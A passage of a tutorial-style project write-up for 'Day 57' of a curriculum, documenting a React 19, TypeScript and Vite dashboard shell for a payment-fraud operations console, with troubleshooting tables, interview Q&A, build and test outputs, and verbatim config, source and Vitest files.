   - `<span data-testid="probe-cycle-value">`: old child `'#1'`, new child `'#2'` -> **1 `textContent` write**.
   - `<span data-testid="probe-action-value">`: `'INITIAL_MOUNT'` -> `'REVIEW_STATE_SAMPLE'` -> **1 `textContent` write**.
   - `<span data-testid="probe-score-value">`: `'18 / 100'` -> `'54 / 100'` -> **1 `textContent` write**.
   - `<span data-testid="probe-band-value">`: `'CLEARED'` -> `'REVIEW'` -> **1 `textContent` write**.
   - `<span data-testid="probe-log" last_commit_utc>`: timestamp updates -> **1 `textContent` write**.
5. **Browser Paint:** Zero layout box sizes change, so the GPU composites the updated monochrome cyan digits cleanly in `< 0.5 ms`!

### Trace 2: Tracing TypeScript Control-Flow Narrowing in `bandForScore`
```ts
function bandForScore(score: number): 'CLEARED' | 'REVIEW' | 'DECLINED' {
  if (score >= 70) return 'DECLINED';
  if (score >= 30) return 'REVIEW';
  return 'CLEARED';
}
```
Because TypeScript analyzes **exhaustiveness** across every return branch, forgetting the final `return 'CLEARED'` immediately triggers `TS2366: Function lacks ending return statement and return type does not include 'undefined'`. Combined with `strict: true`, NO invalid band label can ever reach a React view!

---

## 7. Architectural Trade-Off Analysis (`Vite vs Next.js`, `Custom Tokens vs Day 58 Tailwind`, `Vitest JSDOM vs Headless Browser`)

| Decision Axis | Choice Made on Day 57 | Rejected Alternative | Concrete Engineering Rationale |
| :--- | :--- | :--- | :--- |
| **React Framework / Bundler** | **`Vite 8 + React 19 SPA`** | `Next.js 14 SSR` (outdated `frontend/README.md` stub) or `Create React App` | CRA is deprecated; Next.js SSR adds a heavy Node runtime server unnecessary for an internal real-time WebSocket operations console. Vite delivers `313ms` cold boot, instant HMR, static `dist/` deployable via Nginx/CDN, and exact alignment with our **Day 57 curriculum** (`React 19, TypeScript, and Vite`)! |
| **Day 57 Styling Strategy** | **Layered `--nv-*` CSS Custom Tokens (`tokens.css`)** | Jumping ahead to TailwindCSS / Shadcn UI on Day 57 | Keeps **Day 57** strictly isolated to React/TS/Vite setup while handing **Day 58** clean dark obsidian color/radius primitives ready for Tailwind + Shadcn composition. |
| **Test Harness** | **`Vitest 5 + Testing Library + JSDOM`** | No tests until Day 64, OR slow Playwright on every save | `Vitest` shares `vite.config.ts` identically (`0` config skew) and executes `5` DOM reconciliation tests in `154ms` — supplemented by live HTTP ESM verification in `verify_day57_react.ps1`! |
| **Dev Backend Wiring** | **Vite `server.proxy` (`/api/gateway`, `/api/fraud`, `/ws`)** | Hardcoding `http://127.0.0.1:8080` in `.tsx` files + wildcard CORS | Zero browser CORS errors locally, and identical relative URLs work unchanged behind Phase 6 Kubernetes Ingress! |

---

## 8. Real Discovery & Troubleshooting Playbook (`TS5102: baseUrl Removed in TypeScript 7.1.2` + `10` Common Frontend Pitfalls)

### Live Issue Caught & Fixed During Day 57 Verification (`TypeScript 7.1.2` Breaking Change)
When we first executed `npm run typecheck` (`tsc -b --noEmit`) with `typescript@7.1.2`, the native compiler immediately flagged:
```text
tsconfig.app.json(26,5): error TS5102: Option 'baseUrl' has been removed.
Please remove it from your configuration.
  Use '"paths": {"*": ["./*"]}' instead.
```
- **Why It Happened:** Legacy TypeScript 4/5 projects commonly paired `"baseUrl": "."` with `"paths": { "@/*": ["./src/*"] }`. Modern **TypeScript 7** deprecated and removed `baseUrl` completely because `paths` resolves cleanly relative to the `tsconfig.json` directory directly without ambiguous root fallbacks!
- **Exact Fix Applied:** Removed `"baseUrl": "."` from [`frontend/tsconfig.app.json`](../../../frontend/tsconfig.app.json) while keeping `"paths": { "@/*": ["./src/*"] }`. Re-running `verify_day57_react.ps1` immediately passed `tsc -b --noEmit`, `5/5` Vitest specs, `156ms` Vite build, and live `127.0.0.1:15173` HTTP probes!

### Common Frontend Pitfalls & Exact Fixes (`Symptom -> Cause -> Fix`)

| # | Symptom Observed | Root Cause | Verified Solution |
| :---: | :--- | :--- | :--- |
| **1** | `error TS5102: Option 'baseUrl' has been removed` | Using pre-TS7 `tsconfig` snippet with TypeScript `7.1.2` | Remove `"baseUrl": "."`; keep relative `"paths": { "@/*": ["./src/*"] }`. |
| **2** | `@/` import resolves in VS Code / `tsc` but fails in `vite dev` or `vitest` | Path alias added only to `tsconfig.app.json`, missing in `vite.config.ts` | Define `resolve.alias['@'] = fileURLToPath(new URL('./src', import.meta.url))` in `vite.config.ts`. |
| **3** | `document.getElementById('root')` throws TS error `'HTMLElement \| null' is not assignable` | `strict: true` catches potential missing `#root` element at compile time | Guard explicitly with `if (!rootContainer) throw new Error(...)` before `createRoot(...)`. |
| **4** | `Vitest` fails with `expect(...).toBeInTheDocument is not a function` | Missing `@testing-library/jest-dom/vitest` side-effect import or `types` entry | Import `@testing-library/jest-dom/vitest` in `tests/setup.ts` + add `"@testing-library/jest-dom"` to `tsconfig.app.json`. |
| **5** | Clicking buttons in second test sees leftover DOM from first test | JSDOM document shared across tests without `cleanup()` | Call `afterEach(() => cleanup())` inside `tests/setup.ts`. |
| **6** | Console logs print twice on page load in `npm run dev` | React 19 `<StrictMode>` intentionally double-runs renders in dev to catch impure side effects | Expected behavior! Never remove `<StrictMode>`; keep renders pure and clean up effects. |
| **7** | `npm run dev` binds `[::1]:5173` and curl/PowerShell `127.0.0.1:5173` refuses connection | Node/Vite defaulted to IPv6 `localhost` instead of IPv4 `127.0.0.1` | Pass explicit `--host 127.0.0.1` in `package.json` `"dev"` script & `vite.config.ts`. |
| **8** | Browser throws CORS error calling Go Gateway `:8080` from React `:5173` | Direct cross-port URL bypasses Same-Origin Policy | Route UI fetches through `/api/gateway/*` -> Vite `server.proxy`. |
| **9** | `npm warn EBADENGINE` on `jsdom@31.3.0` (`^24.15.0` vs `v24.14.0`) | `jsdom` prefers patch `.15`, runs cleanly on `v24.14.0` | Verified all `5/5` JSDOM specs pass in `154ms` on Node `v24.14.0`. |
| **10** | Browser caches stale `.js` after production deploy | Non-hashed filename in `dist/` | Vite emits content-hashed chunks (`index-DsfWu_4G.js`, `react-vendor-BiUY56GW.js`). |

---

## 9. Step-by-Step Hands-On Beginner Verification Laboratories (`Labs A-D`)

1. **Lab A — Watch Vite's Sub-Second Native ESM Delivery in Network DevTools:**
   Start `npm run dev` inside `frontend/`, open `http://127.0.0.1:5173/` -> Press `F12` (`Network` tab, filter `JS`) -> Refresh. Observe the browser fetching individual readable modules (`/src/main.tsx`, `/src/App.tsx`, `/src/components/BlankWorkspaceCanvas.tsx`) rather than one giant obfuscated `bundle.js`!
2. **Lab B — Prove React 19 Virtual DOM Selective Commit Using Chrome DevTools:**
   Switch to the **`Virtual DOM Probe`** tab -> Right-click the `NOVARIS` header text -> *Inspect* -> Click **`Trigger Triage State (54)`**. Watch DevTools flash purple ONLY around the changed telemetry `<span>` values on the right—zero flash on `<header>` or `<footer>`!
3. **Lab C — Intentional TypeScript Guardrail Drill:**
   Temporarily pass `activeView="invalid-tab"` inside `App.tsx` (in memory or revert after testing) and run `npm run typecheck`. Watch `tsc -b --noEmit` block the typo before any browser opens!
4. **Lab D — Run Full Cross-Platform 4-Stage Automated Verification Gate:**
   Run `.\scripts\frontend\verify_day57_react.ps1` from repo root to observe TypeScript check, Vitest JSDOM execution, Vite Rolldown production chunking, and live `HTTP 200` dev server probes end-to-end.

---

## 10. Principal Frontend & FinTech Systems Interview Q&A Bank (`20` Deep Questions)

1. **Q: Why does React compare Virtual DOM trees in JavaScript instead of querying or diffing real DOM nodes directly?**  
   *A:* Reading/mutating real C++ browser DOM nodes triggers synchronous style recalculation and layout geometry checks across browser IPC/rendering engines, whereas React Fiber nodes are lightweight plain JS objects (~hundreds of bytes) diffed purely in V8 heap memory before committing one batched DOM write pass.
2. **Q: How does React reconcile trees in $O(n)$ when exact tree edit distance is $O(n^3)$?**  
   *A:* React trades mathematical worst-case generality for two UI heuristics: (1) elements of different types rebuild subtrees rather than cross-matching deeply (`<BlankWorkspaceCanvas>` vs `<VirtualDomProbe>`), and (2) dynamic sibling lists carry stable developer-assigned `key` attributes (`slot.id`).
3. **Q: Why did NOVARIS choose React 19 + Vite SPA over Next.js SSR for an internal payment ops & fraud triage console?**  
   *A:* An authenticated internal operations deck streams high-frequency private WebSocket events (`3,500+ TPS` telemetry & `SHAP` queues) rather than indexing public SEO marketing pages. Vite removes unnecessary SSR server hops, boots locally in `313ms`, produces static cache-busted assets (`156ms` build), and leaves backend state cleanly in Go (`:8080`) and Fraud-ML (`:8090`).
4. **Q: Why must real-time dashboards avoid `index` (`map((_, idx) => ...)`) as a React `key` in live transaction queues?**  
   *A:* When Day 59 prepends a new flagged payment at index `0`, every existing row shifts index (`0->1`, `1->2`). Using array index tricks React into mutating every single row down the table AND attaches analyst checkboxes/expanded SHAP drawers to the wrong transaction ID! Immutable `transaction_id` keys prevent financial operator mis-attribution bugs.
5. **Q: What concrete bug does `<StrictMode>` catch before Day 59 WebSockets?**  
   *A:* Double-running effect mount/cleanup cycles exposes missing `ws.close()` cleanup handlers immediately locally instead of leaking duplicate live sockets in operators' tabs.
6. **Q: Why use functional state updates (`setProbe(prev => ...)`) instead of `setProbe({ ...probe, renderCycle: probe.renderCycle + 1 })`?**  
   *A:* Under React 19 automatic batching, two rapid updates inside one handler reading stale closure `probe` lose one increment (`lost update`); `prev => ...` reads the latest queued state atomically.
7. **Q: Why split `react-vendor` into its own chunk in `vite.config.ts`?**  
   *A:* Framework bytes (`67.92 kB` gzip) rarely change across sprints, whereas UI components (`4.58 kB` gzip) change daily. Separating hashes maximizes long-lived CDN/browser cache hits.
8. **Q: Why avoid mock arrays like `$14,892,100` in Day 57's blank shell?**  
   *A:* Fake UI telemetry masquerading as real data hides unimplemented API integrations and gives false stakeholder confidence; explicit `SCHEDULED` slots enforce zero-mock honesty until Days 59–64 wire real sockets.
9. **Q: Why configure `server.proxy` in `vite.config.ts` instead of enabling `CORS: *` everywhere?**  
   *A:* Wildcard CORS weakens browser CSRF/origin protections on financial portals; reverse proxying `/api/gateway`, `/api/fraud`, and `/ws` makes browser requests strictly same-origin in both dev and K8s Ingress production.
10. **Q: What does `verbatimModuleSyntax` + `erasableSyntaxOnly` protect in TypeScript 7?**  
    *A:* Guarantees clean per-file transpilation (used by Vite Oxc/esbuild), prevents accidental runtime circular imports from type-only files, and removes non-standard TS-only runtime enums.
11. **Q: What does `"noUncheckedIndexedAccess": true` prevent when Day 61 plots top SHAP risk factors?**  
    *A:* Forces explicit `undefined` handling (`factors[0]?.feature`) when a low-risk payment returns fewer SHAP drivers than expected, eliminating runtime crash screens.
12. **Q: Why assert `expect(screen.getByTestId('novaris-shell-header')).toBe(headerBefore)` in `tests/App.test.tsx`?**  
    *A:* Proves at the live DOM reference level (not merely text presence!) that React's reconciler preserved `<header>` across state switches instead of destructively remounting the page.
13. **Q: Why separate CSS custom properties (`tokens.css`) before Day 58 installs TailwindCSS?**  
    *A:* Semantic tokens (`--nv-bg-canvas`, `--nv-accent-cyan`) avoid hex duplication and integrate directly into Tailwind `@theme` & Shadcn CSS variables on Day 58.
14. **Q: Why bind Vite explicitly to `127.0.0.1` instead of `0.0.0.0` or generic `localhost` in dev scripts?**  
    *A:* Avoids Windows IPv4/IPv6 dual-stack DNS lookup delays (`::1` vs `127.0.0.1` adding `300ms–2s` curl/PowerShell hangs) and limits local dev surface to loopback cleanly.
15. **Q: How does Vite pre-bundle `react` & `react-dom` while keeping our `src/` bundleless?**  
    *A:* CommonJS/multi-file npm dependencies (`react` internally uses hundreds of small files/CJS exports) would trigger HTTP request storms if loaded raw, so Vite pre-bundles `node_modules` once into `.vite/deps/` ESM while serving our own `src/*.tsx` unbundled on demand!
16. **Q: Why include `@media (prefers-reduced-motion: reduce)` inside `tokens.css`?**  
    *A:* Production enterprise banking UIs follow WCAG accessibility standards—operators with motion sensitivity can disable pulsing heartbeat animations without breaking data visibility.
17. **Q: What happens if `#root` is deleted or renamed in `index.html`?**  
    *A:* `src/main.tsx` fails loudly with an explicit `NOVARIS bootstrap error: missing #root mount element in index.html` instead of opaque `TypeError: target container is not a DOM element`.
18. **Q: Why run `tsc -b` BEFORE `vite build` inside `package.json` `"build"`?**  
    *A:* Vite strips types quickly during bundling without performing cross-file semantic type checking; chaining `tsc -b && vite build` guarantees zero broken props ever ship into `dist/`.
19. **Q: How does `Vitest` beat standalone `Jest` in a Vite + React 19 + TS 7 repo?**  
    *A:* `Jest` requires duplicating module mappers, CSS mocks, ESM flags, and Babel configs (`jest.config.js`), whereas `Vitest` reuses `vite.config.ts` (`@/` aliases, TSX transforms, `import.meta.env`) natively!
20. **Q: How will Days 58–64 extend today's files cleanly without refactoring Day 57?**  
    *A:* Day 58 adds Tailwind/Shadcn inside `styles/` & `components/ui/`, Day 59 attaches custom `useWebSocket` hooks to `/ws`, Day 60–61 replace `BlankWorkspaceCanvas` slots with `Apache ECharts` + `TreeSHAP` triage panels, and Days 63–64 wire `TanStack Query` into `/api/gateway` & `/api/fraud` cleanly!

---
## 11. Complete Verbatim Executed Command Outputs & Certified Proof

### 11.1 Executed NPM Package Resolution & Security Audit (`frontend/`)

```text
added 99 packages, and audited 100 packages in 24s

22 packages are looking for funding
  run `npm fund` for details

found 0 vulnerabilities
novaris-ops-dashboard@0.1.0 C:\Users\Tokachichu SriCharan\OneDrive\Documents\GitHub\novaris\frontend
+-- @testing-library/dom@10.4.2
+-- @testing-library/jest-dom@8.0.0
+-- @testing-library/react@16.3.3
+-- @types/node@24.19.5
+-- @types/react-dom@19.3.0
+-- @types/react@19.3.4
+-- @vitejs/plugin-react@6.4.0
+-- jsdom@31.3.0
+-- react-dom@19.3.1
+-- react@19.3.1
+-- typescript@7.1.2
+-- vite@8.4.5
`-- vitest@5.1.2
```

### 11.2 Executed 4-Stage Automated Verification Gate (`scripts/frontend/verify_day57_react.ps1`)

```text
==================================================================
 NOVARIS DAY 57 VERIFICATION: React 19 + TypeScript + Vite Shell  
==================================================================
[1/4] Running strict TypeScript check (npm run typecheck)...

> novaris-ops-dashboard@0.1.0 typecheck
> tsc -b --noEmit

[2/4] Running Vitest + Testing Library DOM specs (npm run test)...

> novaris-ops-dashboard@0.1.0 test
> vitest run


 RUN  v5.1.2 C:/Users/Tokachichu SriCharan/OneDrive/Documents/GitHub/novaris/frontend

 ✓ tests/App.test.tsx (5 tests) 154ms

 Test Files  1 passed (1)
      Tests  5 passed (5)
   Start at  17:10:44
   Duration  2.13s (environment 69%, setup 15%, tests 8%, transform 7%, import 1%)

[3/4] Building production Vite bundle (npm run build)...

> novaris-ops-dashboard@0.1.0 build
> tsc -b && vite build

vite v8.4.5 building client environment for production...
transforming...
✓ 22 modules transformed.
rendering chunks...
computing gzip size...
dist/index.html                         1.97 kB │ gzip:  1.08 kB
dist/assets/index-BisFhF9h.css         10.05 kB │ gzip:  2.72 kB
dist/assets/index-DsfWu_4G.js          13.09 kB │ gzip:  4.58 kB │ map:    33.82 kB
dist/assets/react-vendor-BiUY56GW.js  217.91 kB │ gzip: 67.92 kB │ map: 1,051.83 kB

✓ built in 156ms
[4/4] Booting live Vite dev server on http://127.0.0.1:15173 and probing ESM delivery...

  VITE v8.4.5  ready in 313 ms

  ➜  Local:   http://127.0.0.1:15173/
  -> GET /                  : HTTP 200 (<div id='root'></div> verified)
  -> GET /@vite/client      : HTTP 200 (HMR client active)
  -> GET /src/main.tsx      : HTTP 200 (React 19 createRoot compiled)
  -> GET /src/App.tsx       : HTTP 200 (Blank shell JSX compiled)
DAY_57_REACT_VITE_SHELL_VERIFIED
```

---

## 12. Step-by-Step Beginner Reproduction Commands (Windows PowerShell & Linux/macOS/WSL2 Bash)

### 12.1 Full Automated Gate (Recommended One-Command Verification)

```powershell
# Windows PowerShell (from repository root):
Set-Location "C:\Users\Tokachichu SriCharan\OneDrive\Documents\GitHub\novaris"
powershell -NoProfile -ExecutionPolicy Bypass -File .\scripts\frontend\verify_day57_react.ps1
```

```bash
# Linux / macOS / WSL2 Bash:
bash ./scripts/frontend/verify_day57_react.sh
```

### 12.2 Individual Developer Workflow Commands (`frontend/`)

```powershell
Set-Location "C:\Users\Tokachichu SriCharan\OneDrive\Documents\GitHub\novaris\frontend"

# 1. Fresh clean dependency install:
npm install

# 2. Strict TypeScript type-check across app + Vite config (0 emitted files):
npm run typecheck

# 3. Execute Vitest + JSDOM + Testing Library unit/reconciliation suite (`5/5`):
npm run test

# 4. Compile TypeScript + Vite Rolldown production bundle (`dist/`):
npm run build

# 5. Start interactive live Vite HMR dev server at http://127.0.0.1:5173:
npm run dev
```

---

## 13. Appendix A — Verbatim Frontend Configuration & Build Source (`package.json`, `tsconfig.*.json`, `vite.config.ts`, `index.html`, `vite-env.d.ts`)

### A.1 `frontend/package.json`

```json
{
  "name": "novaris-ops-dashboard",
  "private": true,
  "version": "0.1.0",
  "description": "NOVARIS Phase 5 Operations Dashboard, Live WebSocket Stream, TreeSHAP Analyst Triage UI & Checkout Simulator (React 19 + TypeScript + Vite)",
  "type": "module",
  "scripts": {
    "dev": "vite --host 127.0.0.1 --port 5173",
    "build": "tsc -b && vite build",
    "preview": "vite preview --host 127.0.0.1 --port 4173",
    "typecheck": "tsc -b --noEmit",
    "test": "vitest run",
    "test:watch": "vitest",
    "test:coverage": "vitest run --coverage"
  },
  "dependencies": {
    "react": "^19.3.1",
    "react-dom": "^19.3.1"
  },
  "devDependencies": {
    "@testing-library/dom": "^10.4.2",
    "@testing-library/jest-dom": "^8.0.0",
    "@testing-library/react": "^16.3.3",
    "@types/node": "^24.0.0",
    "@types/react": "^19.3.4",
    "@types/react-dom": "^19.3.0",
    "@vitejs/plugin-react": "^6.4.0",
    "jsdom": "^31.3.0",
    "typescript": "^7.1.2",
    "vite": "^8.4.5",
    "vitest": "^5.1.2"
  },
  "engines": {
    "node": ">=22.0.0",
    "npm": ">=10.0.0"
  }
}
```

### A.2 `frontend/tsconfig.app.json` & `frontend/tsconfig.node.json`

```json
{
  "compilerOptions": {
    "tsBuildInfoFile": "./node_modules/.tmp/tsconfig.app.tsbuildinfo",
    "target": "ES2023",
    "useDefineForClassFields": true,
    "lib": ["ES2023", "DOM", "DOM.Iterable"],
    "module": "ESNext",
    "types": ["vite/client", "vitest/globals", "@testing-library/jest-dom"],
    "skipLibCheck": true,

    "moduleResolution": "bundler",
    "allowImportingTsExtensions": true,
    "verbatimModuleSyntax": true,
    "moduleDetection": "force",
    "noEmit": true,
    "jsx": "react-jsx",

    "strict": true,
    "noUnusedLocals": true,
    "noUnusedParameters": true,
    "erasableSyntaxOnly": true,
    "noFallthroughCasesInSwitch": true,
    "noUncheckedSideEffectImports": true,
    "noUncheckedIndexedAccess": true,

    "paths": {
      "@/*": ["./src/*"]
    }
  },
  "include": ["src", "tests"]
}
```

```json
{
  "compilerOptions": {
    "tsBuildInfoFile": "./node_modules/.tmp/tsconfig.node.tsbuildinfo",
    "target": "ES2023",
    "lib": ["ES2023"],
    "module": "ESNext",
    "types": ["node"],
    "skipLibCheck": true,

    "moduleResolution": "bundler",
    "allowImportingTsExtensions": true,
    "verbatimModuleSyntax": true,
    "moduleDetection": "force",
    "noEmit": true,

    "strict": true,
    "noUnusedLocals": true,
    "noUnusedParameters": true,
    "erasableSyntaxOnly": true,
    "noFallthroughCasesInSwitch": true,
    "noUncheckedSideEffectImports": true
  },
  "include": ["vite.config.ts"]
}
```

### A.3 `frontend/vite.config.ts`

```typescript
import { fileURLToPath, URL } from 'node:url';
import react from '@vitejs/plugin-react';
import { defineConfig } from 'vitest/config';

export default defineConfig({
  plugins: [react()],
  resolve: {
    alias: {
      '@': fileURLToPath(new URL('./src', import.meta.url)),
    },
  },
  server: {
    host: '127.0.0.1',
    port: 5173,
    strictPort: false,
    proxy: {
      '/api/gateway': {
        target: 'http://127.0.0.1:8080',
        changeOrigin: true,
        rewrite: (path) => path.replace(/^\/api\/gateway/, ''),
      },
      '/api/fraud': {
        target: 'http://127.0.0.1:8090',
        changeOrigin: true,
        rewrite: (path) => path.replace(/^\/api\/fraud/, ''),
      },
      '/ws': {
        target: 'ws://127.0.0.1:8080',
        ws: true,
      },
    },
  },
  preview: {
    host: '127.0.0.1',
    port: 4173,
  },
  build: {
    target: 'es2023',
    sourcemap: true,
    rolldownOptions: {
      output: {
        manualChunks(id) {
          if (id.includes('node_modules/react-dom') || id.includes('node_modules/react/')) {
            return 'react-vendor';
          }
          return undefined;
        },
      },
    },
  },
  test: {
    environment: 'jsdom',
    globals: true,
    setupFiles: ['./tests/setup.ts'],
    css: true,
    include: ['tests/**/*.test.{ts,tsx}'],
  },
});
```

---

## 14. Appendix B — Verbatim Domain Types, Design Tokens, CSS & React 19 Shell Source Files

### B.1 `frontend/src/types/shell.ts`

```typescript
export type ShellViewMode = 'canvas' | 'vdom-probe' | 'blueprint';
export type ShellDensity = 'comfortable' | 'compact';
export type ModuleSlotStatus = 'ACTIVE' | 'NEXT_DAY_58' | 'SCHEDULED';

export interface Phase5ModuleDescriptor {
  readonly id: string;
  readonly dayLabel: string;
  readonly title: string;
  readonly stack: string;
  readonly summary: string;
  readonly status: ModuleSlotStatus;
}

export interface ShellEnvironmentConfig {
  readonly appName: string;
  readonly buildPhase: string;
  readonly reactVersion: string;
  readonly gatewayBaseUrl: string;
  readonly fraudMlBaseUrl: string;
  readonly webSocketUrl: string;
  readonly isStrictDevMode: boolean;
}

export interface VirtualDomProbeState {
  readonly renderCycle: number;
  readonly lastMutationKind: string;
  readonly mutatedAtIso: string;
  readonly simulatedRiskScore: number;
}
```

### B.2 `frontend/src/config/environment.ts`

```typescript
import { version as reactRuntimeVersion } from 'react';
import type { Phase5ModuleDescriptor, ShellEnvironmentConfig } from '@/types/shell';

export function getShellEnvironmentConfig(): ShellEnvironmentConfig {
  return Object.freeze({
    appName: import.meta.env.VITE_APP_TITLE?.trim() || 'NOVARIS Operations Console',
    buildPhase: 'Phase 5 • Day 57 Shell',
    reactVersion: reactRuntimeVersion,
    gatewayBaseUrl: import.meta.env.VITE_GATEWAY_URL?.trim() || '/api/gateway',
    fraudMlBaseUrl: import.meta.env.VITE_FRAUD_ML_URL?.trim() || '/api/fraud',
    webSocketUrl: import.meta.env.VITE_WS_URL?.trim() || '/ws',
    isStrictDevMode: Boolean(import.meta.env.DEV),
  });
}

export const PHASE5_CAPABILITY_SLOTS: readonly Phase5ModuleDescriptor[] = Object.freeze([
  {
    id: 'core-shell',
    dayLabel: 'DAY 57 • LIVE NOW',
    title: 'React 19 + Vite TS Shell',
    stack: 'React 19 • TypeScript 7 • Vite 8',
    summary:
      'Strict-typed Virtual DOM root, modular tokens, HMR fast refresh, and Vitest verification harness online.',
    status: 'ACTIVE',
  },
  {
    id: 'ui-foundation',
    dayLabel: 'DAY 58 • NEXT',
    title: 'Design System & Navigation',
    stack: 'TailwindCSS • Shadcn UI',
    summary:
      'Composable banking design primitives, responsive sidebar rail, and dark/high-contrast operator theming.',
    status: 'NEXT_DAY_58',
  },
  {
    id: 'ws-stream',
    dayLabel: 'DAY 59',
    title: 'Full-Duplex WebSocket Stream',
    stack: 'Native WebSocket • Go WS Hub',
    summary:
      'Zero-polling bi-directional event push streaming live settled & flagged payments directly to the browser.',
    status: 'SCHEDULED',
  },
  {
    id: 'echarts-ops',
    dayLabel: 'DAY 60',
    title: 'Ops Throughput & Latency Deck',
    stack: 'Apache ECharts • Live Ring Buffer',
    summary:
      'Interactive canvas charts visualizing real-time TPS and sub-12ms P50/P95/P99 Fraud-ML inference latency.',
    status: 'SCHEDULED',
  },
  {
    id: 'shap-triage',
    dayLabel: 'DAY 61',
    title: 'Analyst Triage & SHAP Workbench',
    stack: 'TreeSHAP Attribution • 30-70 Queue',
    summary:
      'Human-in-the-loop review workbench displaying ranked SHAP risk drivers to emit confirmed ground-truth labels.',
    status: 'SCHEDULED',
  },
  {
    id: 'checkout-wire',
    dayLabel: 'DAYS 63–64',
    title: 'Merchant Checkout Simulator',
    stack: 'TanStack Query • Zero Mock Data',
    summary:
      'Live checkout demo firing authenticated payments through Go Gateway + ONNX scoring into the ops feed.',
    status: 'SCHEDULED',
  },
]);
```

### B.3 `frontend/src/App.tsx` & `frontend/src/main.tsx`

```tsx
import { useState } from 'react';
import { ArchitectureBlueprintPane } from '@/components/ArchitectureBlueprintPane';
import { BlankWorkspaceCanvas } from '@/components/BlankWorkspaceCanvas';
import { ShellHeader } from '@/components/ShellHeader';
import { VirtualDomProbe } from '@/components/VirtualDomProbe';
import { getShellEnvironmentConfig } from '@/config/environment';
import type { ShellDensity, ShellViewMode } from '@/types/shell';

export function App() {
  const env = getShellEnvironmentConfig();
  const [activeView, setActiveView] = useState<ShellViewMode>('canvas');
  const [density, setDensity] = useState<ShellDensity>('comfortable');

  function handleToggleDensity(): void {
    setDensity((prev) => (prev === 'comfortable' ? 'compact' : 'comfortable'));
  }

  return (
    <div className="nv-app-frame" data-density={density} data-testid="novaris-app-frame">
      <ShellHeader
        env={env}
        activeView={activeView}
        density={density}
        onSelectView={setActiveView}
        onToggleDensity={handleToggleDensity}
      />

      <main className="nv-main" data-testid="novaris-main-workspace">
        {activeView === 'canvas' && <BlankWorkspaceCanvas env={env} />}
        {activeView === 'vdom-probe' && <VirtualDomProbe />}
        {activeView === 'blueprint' && <ArchitectureBlueprintPane env={env} />}
      </main>

      <footer className="nv-footer" data-testid="novaris-shell-footer">
        <div className="nv-footer-inner">
          <span>{env.appName} • Phase 5 Blank Shell</span>
          <span>
            Mode: {env.isStrictDevMode ? 'Vite Native ESM Dev' : 'Production Bundle'} • Zero Mock
            Data
          </span>
        </div>
      </footer>
    </div>
  );
}

export default App;
```

```tsx
import { StrictMode } from 'react';
import { createRoot } from 'react-dom/client';
import { App } from '@/App';
import '@/styles/tokens.css';
import '@/styles/shell.css';

const rootContainer = document.getElementById('root');

if (!rootContainer) {
  throw new Error('NOVARIS bootstrap error: missing `#root` mount element in index.html');
}

createRoot(rootContainer).render(
  <StrictMode>
    <App />
  </StrictMode>,
);
```

---

## 15. Appendix C — Verbatim Vitest Suite & Cross-Platform Live Verification Runners (`tests/`, `scripts/frontend/`)

### C.1 `frontend/tests/App.test.tsx`

```tsx
import { fireEvent, render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { App } from '@/App';
import { PHASE5_CAPABILITY_SLOTS, getShellEnvironmentConfig } from '@/config/environment';

describe('NOVARIS Day 57 — React 19 + TypeScript + Vite Operations Blank Shell', () => {
  it('renders the blank shell header, live React 19 badge, and zero-mock workspace', () => {
    render(<App />);
    expect(screen.getByRole('heading', { name: 'NOVARIS' })).toBeInTheDocument();
    expect(screen.getByTestId('shell-live-indicator')).toHaveTextContent(/SHELL LIVE • REACT 19/i);
    expect(
      screen.getByRole('heading', {
        name: /Blank Operations Shell Verified & Ready for Phase 5 Modules/i,
      }),
    ).toBeInTheDocument();
    expect(screen.getByTestId('novaris-shell-footer')).toHaveTextContent(/Zero Mock Data/i);
  });

  it('registers all six Week 9 progressive capability slots cleanly without fake transactions', () => {
    render(<App />);
    expect(PHASE5_CAPABILITY_SLOTS).toHaveLength(6);
    for (const slot of PHASE5_CAPABILITY_SLOTS) {
      expect(screen.getByTestId(`module-slot-${slot.id}`)).toHaveTextContent(slot.title);
    }
    expect(screen.getByTestId('module-slot-core-shell')).toHaveAttribute('data-status', 'ACTIVE');
    expect(screen.getByTestId('module-slot-ui-foundation')).toHaveAttribute(
      'data-status',
      'NEXT_DAY_58',
    );
  });

  it('demonstrates Virtual DOM reconciliation: state updates re-render only changed nodes while header stays mounted', () => {
    render(<App />);
    const headerBefore = screen.getByTestId('novaris-shell-header');
    fireEvent.click(screen.getByRole('tab', { name: 'Virtual DOM Probe' }));
    expect(screen.getByTestId('probe-cycle-value')).toHaveTextContent('#1');
    expect(screen.getByTestId('probe-band-value')).toHaveTextContent('CLEARED');

    fireEvent.click(screen.getByRole('button', { name: /Trigger Triage State \(54\)/i }));
    expect(screen.getByTestId('probe-cycle-value')).toHaveTextContent('#2');
    expect(screen.getByTestId('probe-score-value')).toHaveTextContent('54 / 100');
    expect(screen.getByTestId('probe-band-value')).toHaveTextContent('REVIEW');

    fireEvent.click(screen.getByRole('button', { name: /Trigger High-Risk State \(89\)/i }));
    expect(screen.getByTestId('probe-cycle-value')).toHaveTextContent('#3');
    expect(screen.getByTestId('probe-band-value')).toHaveTextContent('DECLINED');
    expect(screen.getByTestId('novaris-shell-header')).toBe(headerBefore);
  });

  it('toggles layout density attribute and switches to Proxy & Architecture tab cleanly', () => {
    render(<App />);
    const frame = screen.getByTestId('novaris-app-frame');
    expect(frame).toHaveAttribute('data-density', 'comfortable');
    fireEvent.click(screen.getByRole('button', { name: /Switch layout density/i }));
    expect(frame).toHaveAttribute('data-density', 'compact');
    fireEvent.click(screen.getByRole('tab', { name: 'Proxy & Architecture' }));
    expect(
      screen.getByRole('heading', { name: /Polyglot Frontend-to-Backend Routing Topology/i }),
    ).toBeInTheDocument();
  });

  it('exposes frozen same-origin dev proxy defaults in shell environment config', () => {
    const config = getShellEnvironmentConfig();
    expect(Object.isFrozen(config)).toBe(true);
    expect(config.reactVersion.startsWith('19.')).toBe(true);
    expect(config.gatewayBaseUrl).toBe('/api/gateway');
    expect(config.fraudMlBaseUrl).toBe('/api/fraud');
    expect(config.webSocketUrl).toBe('/ws');
  });
});
```

---

## 16. Master Day 57 Quick-Reference Cheat Sheet & Outlook to Day 58 (`TailwindCSS + Shadcn UI`)

```text
================================================================================
   NOVARIS — 84-DAY MASTER CURRICULUM : DAY 57 VERIFICATION SEAL
================================================================================
   Phase              : Phase 5 — Frontend + MLOps (Week 9, Day 57)
   Topic              : React Project Setup (React 19.3.1 + TS 7.1.2 + Vite 8.4.5)
   TypeScript Check   : tsc -b --noEmit -> 0 errors (caught & removed TS5102 baseUrl)
